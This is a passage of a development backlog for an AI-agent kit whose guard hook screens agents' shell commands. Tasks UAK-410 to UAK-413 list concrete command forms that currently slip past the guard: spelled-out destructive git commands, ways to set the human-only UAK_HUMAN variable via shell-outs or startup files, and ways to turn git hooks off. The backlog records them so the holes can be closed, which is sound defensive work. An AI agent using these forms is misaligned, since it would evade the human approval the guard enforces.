- **Acceptance:** what was seen (read on 2026-12-15; follow-ups 45 and 54): doctor skips `commit-msg` in the kit's own repository (lines 110 to 112, "no commit-msg there"), but since UAK-305 its `.githooks` holds `commit-msg` (`ls .githooks`: commit-msg pre-commit pre-push), so deleting it is never said. A FIFO as .claude/settings.json: follow-up 54 says doctor opens the file and would hang; in a bare throwaway repository doctor ended in under 25 s (exit 1, no line about settings), so the case of an installed project is not known, after: in the kit's own repository a missing or non-executable `.githooks/commit-msg` is a WARN that names it and how to restore it (`git checkout origin/main -- .githooks/commit-msg`); in an installed project a FIFO, a folder or a link loop as .claude/settings.json is named and never read, and doctor ends in under 10 s, every case of test_hooks_health.py and test_doctor_stability.py passes unchanged
- **Tests:** the_own_commit_msg_hook_missing_is_said, a_fifo_settings_file_is_named_not_read
- **Verify:** `python3 kit/.uak/tests/test_doctor_own_hooks.py && python3 kit/.uak/tests/test_hooks_health.py`
- **Next step:** the `for hk in pre-commit pre-push commit-msg` loop of kit/.uak/bin/doctor (its commit-msg skip goes into the new block `own-commit-msg`), then `settings_py`, the one place doctor opens .claude/settings.json

## UAK-396 · A wrong kept harness or model has a stated fix

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/docs/CLI.md#row:UAK_HARNESS,#row:UAK_MODEL, kit/.uak/tests/test_kept_identity_fix.py, kit/.uak/tests/timings/test_kept_identity_fix.txt
- **Reads:** kit/.uak/bin/lib/ledger.sh#ledger_end, kit/.uak/bin/hook
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15; follow-ups 27 and 31, reviews of UAK-275): CLI.md's row `UAK_HARNESS` says "a command never replaces a kept value" and gives no way to change a wrong one; `harness` of kit/.uak/bin/bb reads the kept file through `tr -cd 'a-z-'` (bb line 48), so digits and dots of the name are lost, while ledger.sh keeps `A-Za-z0-9._-` (line 38), after: both rows say how to change it: delete `uak-harness` or `uak-model` in the folder `git rev-parse --absolute-git-dir` prints, then give the value once; the test runs those steps in a throwaway worktree and sees the new value kept, the digits of bb's `harness` are UAK-415's, which holds `bb#harness`
- **Tests:** the_stated_fix_changes_a_kept_model
- **Verify:** `python3 kit/.uak/tests/test_kept_identity_fix.py`
- **Next step:** the rows `UAK_HARNESS` and `UAK_MODEL` of kit/.uak/docs/CLI.md

## UAK-397 · The stale message of kit_hashes counts files, and its escape is a tested function

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** scripts/kit_hashes.py, kit/.uak/tests/test_kit_hashes_file_counts.py, kit/.uak/tests/timings/test_kit_hashes_file_counts.txt
- **Reads:** kit/.uak/tests/test_kit_hashes_stale.py
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15; follow-ups 28 and 50, reviews of UAK-272): the message says "N missing" where N counts hashes, then names files (`owner.get(h, h[:12])`), so two line-ending variants of one file count 2 and name 1; extra hashes are shown as 12 hex digits; the workflow escape is a lambda inside the message code (`esc`, line 145) with no test, after: the message counts files and says how many versions each lacks; an extra version is named by the file it was made from when known; `esc` is a top-level function, tested for `%`, `\r`, `\n` and their order (`%` first, so `%0A` in a name stays `%250A`), every case of test_kit_hashes_stale.py passes unchanged
- **Tests:** missing_counts_files_not_hashes, esc_escapes_percent_first
- **Verify:** `python3 kit/.uak/tests/test_kit_hashes_file_counts.py && python3 kit/.uak/tests/test_kit_hashes_stale.py`
- **Next step:** the `files_missing =` and `esc =` lines of scripts/kit_hashes.py

## UAK-398 · The plan's wait readback takes its one-pass path

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/plan.sh#plan_waits_readback, kit/.uak/tests/test_plan_waits_fast_path.py, kit/.uak/tests/timings/test_plan_waits_fast_path.txt
- **Reads:** kit/.uak/bin/lib/backlog.sh#overlaps, kit/.uak/tests/test_plan_scale.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1; follow-up 57, UAK-319's author): the awk program `plan_waits_readback` cuts out of `overlaps()` holds only `region_overlap`, which calls `ent`, `ename` and `ekey`; run with this machine's awk (mawk) it stops with "function ename never defined", "function ent never defined", "function ekey never defined" (exit 2), so the per-pair fallback answers every time, after: the program holds every function `region_overlap` calls (cut with it, or one shared text both read), and the fast path answers; a test counts the programs `plan --check` starts on a plan of 30 tasks (no `normalize_paths` per pair) and compares the fast answers with the fallback's on a table of pairs (same region, other region, whole file, rows), every case of test_plan_scale.py passes unchanged
- **Tests:** the_fast_path_parses_with_this_awk, the_fast_path_answers_as_the_fallback, plan_check_starts_no_program_per_pair
- **Verify:** `python3 kit/.uak/tests/test_plan_waits_fast_path.py && python3 kit/.uak/tests/test_plan_scale.py`
- **Next step:** the `rule=$(awk '/^overlaps\(\)/ …` line of `plan_waits_readback`

## UAK-399 · `merge --wait` waits through a busy lock, and every way it ends is pinned

- **Type:** bug
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/review-merge.sh#merge_wait_run, kit/.uak/tests/test_merge_wait_endings.py, kit/.uak/tests/timings/test_merge_wait_endings.txt
- **Reads:** kit/.uak/tests/test_merge_wait.py
- **Test-First:** yes
- **Acceptance:** the merge gate's library: the merge goes to the human, what was seen (read on 2026-12-15; follow-ups I14 and I20, reviews of UAK-274): `merge_wait_run` stops at any answer but a `MERGE_WAIT … TRAIN:` or `Merge-Engine ci: waiting`, so `MERGE_BUSY` ("another merge holds the lock; nothing was lost. Run uak merge ID again") ends the wait the person asked for; no case of test_merge_wait.py pins `MERGE_HUMAN` or `MERGE_RETURNED` ending the wait, nor a base whose PROJECT.md cannot be read using the default bound, after: `MERGE_BUSY` is waited through, within the same bound and rounds; cases pin `MERGE_HUMAN`, `MERGE_RETURNED`, `MERGE_BUSY` then `OK merge`, and the default bound with an unreadable PROJECT.md; exit codes unchanged, every case of test_merge_wait.py passes unchanged
- **Tests:** a_busy_lock_is_waited_through, merge_human_ends_the_wait, merge_returned_ends_the_wait, an_unreadable_policy_uses_the_default_bound
- **Verify:** `python3 kit/.uak/tests/test_merge_wait_endings.py && python3 kit/.uak/tests/test_merge_wait.py`
- **Next step:** the `case "$rc:$ans"` line of `merge_wait_run`

## UAK-400 · "Tests only grow" reads a skip word inside a string of a new test file as data

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/tests.sh#tf_findings, kit/.uak/tests/test_new_test_table_strings.py, kit/.uak/tests/timings/test_new_test_table_strings.txt
- **Reads:** kit/.uak/bin/lib/tests.sh#TF_SKIP,#TF_SWIFT_SKIP, kit/.uak/tests/test_singular_test_names.py, kit/.uak/tests/test_swift_tests.py
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15; follow-up I18): the awk of `tf_findings` flags the first added line that matches the skip pattern (`if (s ~ sk && skip == "") skip = s`), in an added file (status A) as in an edited one; UAK-256 and UAK-297 each needed a human allow for rows of a new table that held skip words as strings (`"it.skip("`), and their authors' attempts to split the strings were refused by the harness, after: in an added file, a match that lies wholly inside a quoted string on its line is data, not a skip; a skip outside strings is still refused in an added file (`@pytest.mark.skip`, `it.skip(`, `XCTSkip(`, `pytest.skip("why")`); an edited file reads as on main, every case of test_singular_test_names.py and test_swift_tests.py passes unchanged
- **Tests:** a_skip_word_in_a_string_of_a_new_table_is_data, a_real_skip_in_a_new_file_is_still_refused, an_edited_file_reads_as_before
- **Verify:** `python3 kit/.uak/tests/test_new_test_table_strings.py && python3 kit/.uak/tests/test_swift_tests.py`
- **Next step:** the `/^\+/` rule of the awk in `tf_findings` (it reads `TF_NEW` already)

## UAK-401 · The amend's check is held by a case where the other task holds another region of the same file

- **Type:** test
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_amend_other_region.py, kit/.uak/tests/timings/test_amend_other_region.txt
- **Reads:** kit/.uak/bin/lib/plan.sh, kit/.uak/tests/test_amend_after_narrow.py
- **Test-First:** no (the code is right; the hand-in shows the new case red on a copy of plan.sh whose check reads whole files)
- **Acceptance:** what was seen (read on 2026-12-15; follow-up 49, review of UAK-285): test_amend_after_narrow.py has no case where the other task holds another region of the same file, and its passing half does not read back the Paths the amend wrote, after: HACK-002 holds `app/f.py#b`; the amend of HACK-001 that keeps `app/f.py#a` passes and the Paths read back from claims are exactly the ones asked; the amend that adds `app/f.py#b` is refused naming HACK-002
- **Tests:** an_amend_beside_another_region_passes, an_amend_onto_a_held_region_is_refused
- **Verify:** `python3 kit/.uak/tests/test_amend_other_region.py`
- **Next step:** `an_amend_does_not_take_back_what_another_task_took` in kit/.uak/tests/test_amend_after_narrow.py (how its board is built)

## UAK-402 · The installer's lines for a project's own hooks name commit-msg, and an update says what it did not save

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** install.sh#local_patches,#new:block:usage,#new:block:help-flag,#new:block:githooks-kept,#new:block:hook-manager-words, kit/.uak/tests/test_install_own_hooks_words.py, kit/.uak/tests/timings/test_install_own_hooks_words.txt
- **Reads:** kit/.githooks/commit-msg, kit/.uak/tests/test_install_light.py, kit/.uak/tests/test_update_local_patches.py
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-15; follow-ups 26 and 43): the line for a project that keeps its own `.githooks` (install.sh line 638) and the line for another hook manager (line 682) say how to call the kit's pre-commit and pre-push from them and do not name commit-msg (UAK-247); `local_patches` compares blob hashes (`hashlist`) and, for text, hashes without CR (`lfhash`), so a kit file whose mode alone changed, or that was only converted to CRLF, is neither saved nor named; the update ends with exit 1 when the save fails (`local_patches`), and the header (lines 1 to 22) does not say so, after: both lines also say how to call `bash .uak/githooks/commit-msg "$1"`; the update names a mode-only and a CRLF-only change in one line each (nothing to save, and why); the header says an update stops with exit 1 when it cannot save an edited kit file, every case of test_install_light.py and test_update_local_patches.py passes unchanged
- **Tests:** own_hooks_line_names_commit_msg, a_hook_manager_line_names_commit_msg, a_mode_only_change_is_named, a_crlf_only_change_is_named
- **Verify:** `python3 kit/.uak/tests/test_install_own_hooks_words.py && python3 kit/.uak/tests/test_install_light.py`
- **Next step:** the `hooks_path=.githooks; say` line and the `*) say "  ~ core.hooksPath is` line of install.sh, each into a new block (`githooks-kept`, `hook-manager-words`); the header goes into the block `usage`, and the `-h|--help` arm, which prints lines 2 to 20 by number, into `help-flag`, so it prints the block whatever its length; then `local_patches`

## UAK-403 · Kit authors read the Windows traps before they write a test

- **Type:** docs
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** AGENTS.md#new:block:windows-traps
- **Reads:** docs/perf-windows.md, scripts/kit_lint.py
- **Test-First:** no (a document)
- **Acceptance:** what was seen (2026-12-15; follow-up I16): AGENTS.md rule 2 lists the macOS traps (Bash 3.2, BSD awk, `pwd -P`) and none of Windows; `grep -rn cygpath AGENTS.md kit/.uak/docs/` finds nothing. The reviews of v7.0 met each of: paths `D:/` against `/d/`, Git Bash expanding globs and braces in an argument a native program gets, a stand-in on PATH that a native program does not see, CRLF in files a test writes, after: a block of at most 8 lines under rule 2: use the path form git prints (`git rev-parse --show-toplevel`), `cygpath -w` only for a native Windows program; quote an argument with `*` or `{` for a native program; put a stand-in on PATH as an `.exe`-free script only for bash callers; write test files with `newline="\n"` (Python) or `printf`; each line names the review or the incident it comes from, `python3 scripts/kit_lint.py` passes
- **Tests:** none
- **Verify:** `python3 scripts/kit_lint.py`
- **Next step:** rule 2 "Portability" of AGENTS.md

## Part D: what the reviews of v7.0 left open (follow-ups 61 to 121)

Thirty-three tasks from follow-ups 61 to 121 of the maintainer's notes (reviews and authors of 2026-12-04 to 2026-12-10).
Each item was read again on main 0349420e1 on 2026-12-15: in the code, and where it was cheap by one command in a scratch
folder (the guard only asked about strings through `guard check`, never a command run). What is still real is a task.

Order: first the priority and security items (UAK-405 to UAK-416), then raw outside text still printed (UAK-418 to
UAK-422), then the reader of regions, flakes, slow and calendar-bound tests, test gaps, and three documents. Paths are by
region so the tasks run at the same time. The guard tasks each hold their own functions of `kit/.uak/bin/guard` (UAK-410
`norm_cmd` and `shell_words`, UAK-412 `assigns`, `runs_code` and `ask_human`, UAK-413 `hooks_path_off`); UAK-411 adds two
rule functions and waits for UAK-375, which opens `check_bash` to them; UAK-407 adds a block around the prompt entry and
leaves `check_prompt` to UAK-380, and comes after UAK-379 on the settings files. UAK-419 comes after UAK-394 in
`integrate_mutate`. UAK-418 is the one task that cleans the `Unknown command` line. Three tasks touch the merge gate's
library `kit/.uak/bin/lib/review-merge.sh`, each in its own functions: the merge goes to the human (UAK-405, UAK-420,
UAK-421). No task holds a region of UAK-330 or UAK-333, which stay published in v70-final.

## UAK-405 · One squash `uak integrate` reads each side's tree once, not two Git processes per file

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/review-merge.sh#integrated_outside_check, kit/.uak/tests/test_integrate_outside_cost.py, kit/.uak/tests/timings/test_integrate_outside_cost.txt
- **Reads:** kit/.uak/bin/lib/done.sh#integrate_mutate, kit/.uak/tests/test_merge_commit_field.py, kit/.uak/tests/test_integrate_truthful.py, kit/.uak/tests/test_integrate_outside_rows.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 72; read on main 0349420e1 on 2026-12-15): the loop of `integrated_outside_check` runs `git ls-tree "$tip" -- "$path"` and `git ls-tree "$base" -- "$path"` for every path the task's own commits touched (lines 527 to 533). UAK-321 counted about 2992 git processes for the 733 paths of test_merge_commit_field's long_history fixture, about 200 s per integrate on Windows, after: the number of git processes the check starts does not grow with the number of paths: the test puts a `git` wrapper first on PATH that counts its calls, and a task branch of 1 path and one of 500 paths start the same number (at most 6), the same verdicts: mode, type and object are compared per path; a path absent on both sides matches; a path whose mode alone differs does not; a path with a space, a tab, a newline or bytes outside ASCII in its name is compared (the `-z` forms), what must not change: `RM_PROOF` and `RM_REASON` for every case of test_integrate_truthful.py and test_integrate_outside_rows.py, which pass unchanged, the merge goes to the human (review-merge.sh is the merge gate's library)
- **Tests:** outside_check_starts_a_fixed_number_of_git_processes, odd_path_names_are_compared, a_mode_change_is_not_on_the_base, a_path_absent_on_both_sides_matches
- **Verify:** `python3 kit/.uak/tests/test_integrate_outside_cost.py && python3 kit/.uak/tests/test_integrate_truthful.py && python3 kit/.uak/tests/test_integrate_outside_rows.py`
- **Next step:** the `while IFS= read -r -d '' path` loop of `integrated_outside_check`: one `git ls-tree -r -z` per side, joined with the sorted path list

## UAK-406 · A script's own EXIT cleanup runs after the ledger line, also under `set -e` and a failing exit

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/ledger.sh#ledger_owed,#lg_st, kit/.uak/tests/test_ledger_trap_errexit.py, kit/.uak/tests/timings/test_ledger_trap_errexit.txt
- **Reads:** kit/.uak/bin/skill, kit/.uak/tests/test_command_ledger.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 77; played on 2026-12-15 with bash 5.1.16 in a scratch folder): a script of `set -e`, the EXIT trap as `ledger_owed`'s `trap` function writes it (`lg_rc=$?; …; lg_st "$lg_rc"`, then the script's own command `echo OWN-CLEANUP`) and `false` printed `ledger` and ended with `rc=1`: its own cleanup never ran. Of the scripts that call `ledger_owed`, only `kit/.uak/bin/skill` sets `-e` today, and it goes around this with its `quit` helper (skill lines 11 to 15), after: with `set -e`, `set -eu` and `set -o pipefail`, for exit codes 0, 1 and 7, and for a script whose own trap calls `exit`: the ledger line is written once with the script's code, the script's own trap runs whole, and the process ends with the script's code, the change stays in lines 63 to 74 and `lg_st`: line 75 (`$1" EXIT;;`) starts at column 0, so the reader of regions ends `ledger_owed` at line 74 on main (follow-up 88, UAK-423), what must not change: the cases of test_command_ledger.py and test_skill_remove.py
- **Tests:** own_cleanup_runs_under_errexit, the_exit_code_is_the_scripts, a_trap_that_exits_keeps_the_ledger_line
- **Verify:** `python3 kit/.uak/tests/test_ledger_trap_errexit.py && python3 kit/.uak/tests/test_command_ledger.py`
- **Next step:** the `*)` arm of the `trap` function inside `ledger_owed`: errexit off before `lg_st`

## UAK-407 · A message held back as a secret is not shown again by Claude Code, and the documents say what the prompt guard holds and when it lets a message through

- **Type:** bug
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** UAK-379 (the two settings files have no region: the shorter task first)
- **Paths:** kit/.uak/bin/guard#new:block:prompt-entry, kit/.uak/settings/settings.sprint.json, kit/.uak/settings/settings.marathon.json, kit/.uak/docs/SECURITY.md#new:block:prompt-guard, kit/.uak/tests/test_prompt_secret_table.py#the_block_names_kind_place_and_four_characters,#what_is_shown_is_clean, kit/.uak/tests/test_prompt_hook_original.py, kit/.uak/tests/timings/test_prompt_hook_original.txt
- **Reads:** kit/.uak/bin/guard#check_prompt, kit/.uak/tests/test_prompt_block_words.py, kit/.uak/bin/bb#harness, kit/.codex/hooks.json
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 78, 94 and 68; read on main 0349420e1 on 2026-12-15): `grep -rn suppressOriginalPrompt kit/` finds nothing; `check_prompt` ends with its words on stderr and `exit 2` (guard lines 3042 to 3049), and the hooks run `guard prompt` with no harness word (settings.sprint.json line 216), while the bash hook already runs `guard bash claude`. UAK-303's author read on Claude Code's hooks page that a UserPromptSubmit block ends with "Original prompt:" and the whole prompt unless the hook prints `suppressOriginalPrompt` true, so the secret is shown again and may stay in the session's transcript. This draft was written offline: the author reads code.claude.com/docs/en/hooks on the day and quotes the field's words in the comment above the output, after: the settings run `guard prompt claude`; with that word, a held-back message prints on stdout the block JSON the page documents for UserPromptSubmit, with today's words as its reason and `suppressOriginalPrompt` true, and ends as the page says; without the word (Codex, Cursor, `check-prompt`) the output is byte for byte main's. The test parses the JSON and checks the decision, the reason, the field, and that no character of the planted secret is in stdout or stderr, test_prompt_secret_table.py: the labels that still say "four characters" and "show their prefix" (lines 193 and 808, the function name) say what the guard shows since UAK-303 (kind, line and column); the human runs `allow --tests` for that change, SECURITY.md: the block that today lists "API keys … private keys; passwords" (line 73) lists the kinds `check_prompt` holds on main (each named from the code), says that a message the hook does not judge within its 5 s time limit is sent (the hook fails open, follow-up 68), and what the page says of the transcript, what must not change: every case of test_prompt_block_words.py and test_prompt_secret_table.py other than the two labels
- **Tests:** claude_gets_the_block_json_with_the_prompt_suppressed, no_character_of_the_secret_is_printed, other_harnesses_get_mains_words
- **Verify:** `python3 kit/.uak/tests/test_prompt_hook_original.py && python3 kit/.uak/tests/test_prompt_block_words.py && python3 kit/.uak/tests/test_prompt_secret_table.py`
- **Next step:** the `prompt)` arm of guard's last `case` (the new block reads the harness word as `bash)` does, runs `check_prompt` as it is, which UAK-380 holds, and turns its words and its `exit 2` into the JSON)

## UAK-408 · The black box cleans a long line in time linear in its length

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/bb#clean, kit/.uak/tests/test_bb_clean_long_line.py, kit/.uak/tests/timings/test_bb_clean_long_line.txt
- **Reads:** kit/.uak/bin/hook, kit/.uak/tests/test_secret_lists_agree.py, kit/.uak/docs/BLACKBOX.md
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 82; measured on 2026-12-15 on this Jetson, mawk, by sourcing `SECRET_RE` and `clean()` from bb): a line of 20,000 `a` took 4.223 s, one of 5,000 took 0.289 s (four times the length, fifteen times the time). The hooks call bb inside their time limit; UAK-301's author measured about 100 s at 100 KB, after: a line of 100 KB is cleaned in under 1 s and one of 1 MB in under 3 s on Linux CI (the test's bounds, with the measured times in the timing file); the output is still at most 220 characters, no address, home path, temporary path or hexadecimal run that `clean()` on main redacts appears in the output, also when it lies across the place where the line is cut before the regexes (the test plants each kind at that place), what must not change: a line with a secret is still dropped whole (the secret check stays on the raw text); for lines under 4 KB the output is byte for byte main's (a table of 30 lines)
- **Tests:** a_long_line_is_cleaned_in_linear_time, a_redaction_across_the_cut_still_holds, short_lines_give_mains_output
- **Verify:** `python3 kit/.uak/tests/test_bb_clean_long_line.py && python3 kit/.uak/tests/test_secret_lists_agree.py`
- **Next step:** the awk of `clean()` in kit/.uak/bin/bb: the email and hexadecimal `gsub` on a long run of letters

## UAK-409 · test_owner_conflicts_once runs in under 240 s on Windows and its timing file says what it measures

- **Type:** test
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_owner_conflicts_once.py, kit/.uak/tests/timings/test_owner_conflicts_once.txt
- **Reads:** kit/.uak/bin/lib/lint.sh, kit/.uak/bin/lib/backlog.sh, kit/.uak/bin/lib/plan.sh, scripts/kit_lint.py
- **Test-First:** no (it changes a test's cost, not the kit's behaviour)
- **Acceptance:** what was seen (follow-up 69; read on main 0349420e1 on 2026-12-15): the timing file says `ci 70` and `windows 420`, while CI measured 912 s on Windows, 97 s on Linux and 176 s on macOS; `the_lint_output_is_the_same` runs lint three times per case of the corpus (the new code, the old code appended by `with_old_code`, and the slow way), about 1215 extra programs, after: the old code is run as the oracle on a reduced fixture (10 tasks by 10 owners, its outputs compared) and the full corpus compares the new code with the slow way only; every case still asserts byte-equal output, and the corpus still holds at least 20 conflict lines, the file runs under 240 s on Windows (80 % of the 300 s retry bound) on a CI run of the branch; the timing file holds the measured numbers and the run; test_ci_shards.py passes with them, what must not change: the names of the cases and what each proves (the docstring says which oracle each uses)
- **Tests:** the_lint_output_is_the_same, plan_check_is_the_same
- **Verify:** `python3 kit/.uak/tests/test_owner_conflicts_once.py && python3 kit/.uak/tests/test_ci_shards.py`
- **Next step:** `the_lint_output_is_the_same`: the `with_old_code(old)` call and the loop over `corpus()`

## UAK-410 · The guard reads `git.exe`, a quoted `-C` folder and a backslash-newline inside a word as the shell does

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/guard#norm_cmd,#shell_words, kit/.uak/tests/test_guard_word_spellings.py, kit/.uak/tests/timings/test_guard_word_spellings.txt
- **Reads:** kit/.uak/bin/guard#check_bash, kit/.uak/tests/test_guard_command_words.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 107 and 111; played on 2026-12-15 on main 0349420e1 through `bash kit/.uak/bin/guard check '…'`): `git.exe reset --hard` printed `UAK_GUARD: allowed`; `git -C 'a b' branch -D x` printed `UAK_GUARD: allowed`; `git re\` + newline + `set --hard` printed `UAK_GUARD: allowed` (bash joins the two lines into `reset`; `norm_cmd` turns the pair into a space), after: the three are refused with the reasons of `git reset --hard` and `git branch -D`, as Linux reads them and with `UAK_TEST_SHORT=0`; the same for `GIT.EXE`, `/usr/bin/git.exe`, `-C "a b"` and `--git-dir='a b'`, what passes: `git status \` + newline + `--short`; `echo git.exe`; a commit message holding `git.exe reset --hard` in quotes, what must not change: every case of the test_guard_*.py files
- **Tests:** git_exe_is_git, a_quoted_folder_after_C_keeps_the_rule, a_backslash_newline_joins_a_word
- **Verify:** `python3 kit/.uak/tests/test_guard_word_spellings.py && python3 kit/.uak/tests/test_guard_command_words.py`
- **Next step:** `norm_cmd`'s `c=${c//"$bs"$'\n'/ }`, then the word `shell_words` prints for a command word that ends in `git.exe`

## UAK-411 · A dynamic command word before a push to the base, a branch delete or `--no-verify` is asked, and AI lines in tag messages and notes are refused

- **Type:** bug
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** UAK-375
- **Paths:** kit/.uak/bin/guard#new:guard_rule_dynamic_word,#new:guard_rule_tag_notes,#commit_text, kit/.uak/tests/test_guard_tag_notes_dynamic.py, kit/.uak/tests/timings/test_guard_tag_notes_dynamic.txt
- **Reads:** kit/.uak/bin/lib/trailers.sh, kit/.githooks/commit-msg, kit/.uak/tests/test_guard_ai_trailer.py, kit/.uak/tests/test_guard_substitution.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 107 and 86; played on 2026-12-15 on main 0349420e1 through `guard check`): `x=git; $x reset --hard` and `x=git; $x branch -D feat/a` printed `UAK_GUARD: ask · a command whose command word is dynamic …`, but `x=git; $x push origin main`, `x=git; $x push --delete origin feat/a` and `x=git; $x commit --no-verify -m a` printed `UAK_GUARD: allowed`; `git tag -a v1 -m "Co-Authored-By: Claude <noreply@anthropic.com>"` and `git notes add -m "…the same line…"` printed `UAK_GUARD: allowed`, and neither CI nor the commit-msg hook reads a tag message or a note, after: the three dynamic forms are asked with the sentence of the dynamic command word (refused where the harness cannot ask); `git tag` with `-m`, `--message` or `-F FILE` read as commit reads them, and `git notes add`/`append` with `-m` or `-F`, are refused with commit's sentence when they carry an AI co-author or "Generated with" line, what passes: `git tag -a v1 -m "release 7.1"`, `git tag -l`, `git notes show`, `x=git; $x status`, not covered, said in the comment: `gh api -f body=` and `gh pr create --body "$(cat f)"` (CI reads the pull request's text), what must not change: every case of the test_guard_*.py files
- **Tests:** a_dynamic_word_before_a_base_push_is_asked, a_dynamic_word_before_delete_or_no_verify_is_asked, an_ai_line_in_a_tag_message_is_refused, an_ai_line_in_a_note_is_refused, ordinary_tags_and_notes_pass
- **Verify:** `python3 kit/.uak/tests/test_guard_tag_notes_dynamic.py && python3 kit/.uak/tests/test_guard_ai_trailer.py`
- **Next step:** two new functions after `check_bash`, read through `gr_words` and asking through `gr_ask` (UAK-375); the `push|reset|branch|worktree|clean) swd=$swsub;;` arm of `check_bash` and the `*commit*|*gh*pr*` case before the call of `commit_text` show how the dynamic word and a message are read today (`check_bash` itself is UAK-375's)

## UAK-412 · A human-only name written through another program's shell-out or into a shell startup file is asked

- **Type:** bug
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/guard#assigns,#runs_code,#ask_human, kit/.uak/tests/test_guard_name_shell_outs.py, kit/.uak/tests/timings/test_guard_name_shell_outs.txt
- **Reads:** kit/.uak/tests/test_guard_assign_forms.py, kit/.uak/tests/test_guard_human_words.py, kit/.uak/bin/lib/plan.sh
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 116 and 118; played on 2026-12-15 on main 0349420e1 through `guard check`), each printed `UAK_GUARD: allowed`: `rg -c UAK_HUMAN= --hostname-bin=/tmp/p .`; `tee -a ~/.profile <<<'export UAK_HUMAN=1'`; `cat <<'EOF' > ~/.bashrc` with `export UAK_HUMAN=1`; `echo export UAK_HUMAN=1 >> ~/.bashrc`; `sed -n "1e env UAK_HUMAN=1 bash .uak/bin/uak plan x" f`; `tar … --checkpoint-action=exec="env UAK_HUMAN=1 uak plan x"`; `sort --compress-program="env UAK_HUMAN=1 sh" f`; `awk 'BEGIN{"env UAK_HUMAN=1 uak plan x" | getline}'`; `tmux new -d "env UAK_HUMAN=1 uak plan x"`; `docker exec -e UAK_HUMAN=1 c uak`; and `su -c "git push --force" me` (while `bash -c "git push --force"` is refused), after: each of those, and the other carriers of follow-up 116 (`rg --pre`, `zip -TT`, `gh alias set --shell`, `tee >( )`, `parallel`, `kubectl exec -- env`, `su --session-command`, `entr -s`), is read as code that sets the name (asked; refused where the harness cannot ask) for the five names UAK-326 reads; `su -c` and `su --session-command` are read as `bash -c` is by every rule, what passes: `rg -c UAK_HUMAN= f`, `grep -c UAK_HUMAN= f`, `sed -n 1p f`, `tar -cf a.tar f`, `echo UAK_HUMAN is a human variable`, the comment above `ask_human` lists every human command, `land` included (follow-up 86), what must not change: every case of the test_guard_*.py files
- **Tests:** a_name_through_a_reader_shell_out_is_asked, a_name_written_into_a_startup_file_is_asked, su_c_is_read_as_code, plain_reads_of_the_name_pass
- **Verify:** `python3 kit/.uak/tests/test_guard_name_shell_outs.py && python3 kit/.uak/tests/test_guard_assign_forms.py`
- **Next step:** the mention shapes of `assigns` (round 3, the `rg` shape that excludes only `--pre*`), then the `grep -Eq` of `runs_code`

## UAK-413 · The other ways to turn the kit's git hooks off are refused, and the kit's own folder or a read is not

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/guard#hooks_path_off, kit/.uak/tests/test_guard_hooks_path_more.py, kit/.uak/tests/timings/test_guard_hooks_path_more.txt
- **Reads:** kit/.uak/tests/test_guard_hooks_path.py, kit/.uak/bin/wt, kit/.uak/bin/doctor
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 120; played on 2026-12-15 on main 0349420e1 through `guard check`): allowed: `env -S git\ config\ core.hooksPath\ x`, `$(which git) -c core.hooksPath=x commit -m a`, `git${IFS}config core.hooksPath x`, `git difftool --extcmd=sh HEAD`, `git filter-branch --msg-filter cat HEAD`, `GIT_DIR=/tmp/x git commit -m a`. Refused although nothing turns hooks off: `git config core.hooksPath | xargs echo`, `git config --global --edit`, and `git -c core.hooksPath=.githooks commit -m a` (the kit's own folder, while `git config core.hooksPath .githooks` is allowed), each with the sentence "core.hooksPath set by this command … turns the kit's git hooks off", after: the first six are refused with the reason of `hooks_path_off`, as are backticks for the program word, a key built at run time (`core.hooks$(echo P)ath`, already refused, stays so), `git filter-branch --env-filter/--index-filter` and `git --git-dir=… commit`; the three false refusals pass, and a per-command `-c` of the kit's own folders (`.uak/githooks`, `.githooks`) passes as `git config` of them does, the two mutation survivors of UAK-327's review are caught: the row `echo .githooks; git config core.hooksPath '.githooks '` and a `--get`/`--list` read flag, what must not change: every case of the test_guard_*.py files
- **Tests:** env_split_and_substituted_programs_are_refused, filter_branch_difftool_and_git_dir_are_refused, reads_and_the_kits_folder_pass, the_trailing_space_folder_is_not_the_kits
- **Verify:** `python3 kit/.uak/tests/test_guard_hooks_path_more.py && python3 kit/.uak/tests/test_guard_hooks_path.py`
- **Next step:** the loop of `hooks_path_off` over the words of each segment: the program word and the `env -S` split

